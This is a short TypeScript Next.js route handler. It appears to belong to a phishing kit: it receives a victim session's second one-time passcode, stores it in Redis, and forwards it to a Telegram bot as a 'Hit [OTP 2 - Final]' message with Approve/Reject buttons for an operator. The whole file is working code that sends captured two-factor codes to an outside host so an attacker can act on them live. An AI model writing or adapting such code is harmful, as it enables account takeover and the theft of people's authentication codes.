import { NextResponse } from 'next/server';
import { Redis } from '@upstash/redis';

const redis = new Redis({
  url: process.env.UPSTASH_REDIS_REST_URL || '',
  token: process.env.UPSTASH_REDIS_REST_TOKEN || '',
});

export async function POST(request: Request) {
  try {
    const { sessionId, otp2 } = await request.json();
    const sessionKey = `session:${sessionId}`;
    
    const rawData = await redis.get(sessionKey);
    if (!rawData) return NextResponse.json({ success: false });

    const session = typeof rawData === 'string' ? JSON.parse(rawData) : rawData;
    session.otp2 = otp2;
    session.status = 'pending';
    await redis.set(sessionKey, JSON.stringify(session), { ex: 3600 });

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `📱 *Hit [OTP 2 - Final]*\n🆔 ID: \`${sessionId}\`\n🔢 Code 2: \`${otp2}\``,
          parse_mode: 'Markdown',
          // 👇 Add this reply_markup section to render the buttons
          reply_markup: {
            inline_keyboard: [
              [
                { text: '✅ Approve', callback_data: `approve_${sessionId}` },
                { text: '❌ Reject', callback_data: `reject_${sessionId}` }
              ]
            ]
          }
        })
      });
    }

    return NextResponse.json({ success: true });
  } catch {
    return NextResponse.json({ success: false }, { status: 500 });
  }
}
